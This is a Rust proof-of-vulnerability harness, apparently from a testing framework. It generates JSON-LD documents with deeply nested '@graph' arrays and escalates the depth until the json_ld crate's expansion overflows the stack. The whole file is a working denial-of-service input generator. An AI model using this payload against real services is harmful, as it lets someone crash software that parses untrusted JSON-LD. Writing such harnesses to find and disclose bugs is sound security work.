// PoV: json-ld / graph — nested `@graph` values `{"@graph":[{"@graph":…}]}`; recursive expansion
// Amplifier: nested `@graph` values `{"@graph":[{"@graph":…}]}`; recursive expansion
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-02-graph        # escalate

fn generate(n: u64) -> Vec<u8> {
    let open = "{\"@graph\":[";
    let close = "]}";
    let n = n.max(1) as usize;
    let mut s = String::with_capacity((open.len() + close.len()) * n);
    for _ in 0..n {
        s.push_str(open);
    }
    for _ in 0..n {
        s.push_str(close);
    }
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    use json_ld::json_syntax::{JsonParse, JsonValue};
    use json_ld::{JsonLdDocument, JsonLdProcessor, NoJsonLdLoader};
    let text = std::str::from_utf8(data).map_err(|e| e.to_string())?;
    let value = match JsonValue::parse_str(text) {
        Ok((value, _code_map)) => value,
        Err(e) => return Err(format!("json parse: {e}")),
    };
    let input = JsonLdDocument::new(None, None, value);
    match input.expand(NoJsonLdLoader) {
        Ok(_expanded) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
